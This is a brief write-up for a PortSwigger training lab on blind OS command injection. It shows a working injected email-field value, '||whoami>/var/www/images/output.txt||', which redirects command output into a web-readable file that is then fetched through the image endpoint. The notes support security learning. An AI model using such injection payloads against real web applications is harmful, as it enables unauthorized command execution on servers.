## Lab: Blind OS command injection with output redirection
[This lab](https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirectionlab-infoleak-in-version-control-history)
allows to execute OS commands.

### Goal
Execute `whoami` and print the output in file `/var/www/images/output.txt`

### Steps
1. Lab allows to `POST /feedback/submit`, send to **Burp Repeater**
2. Modify `email` parameter to `email=||whoami>/var/www/images/output.txt||`
   ![alt text](image-1.png)
   - It will execute `$ whoami > /var/www/images/output.txt`
3. Use `GET /image?filename=output.txt` in **Burp Repeater**
![alt text](image.png)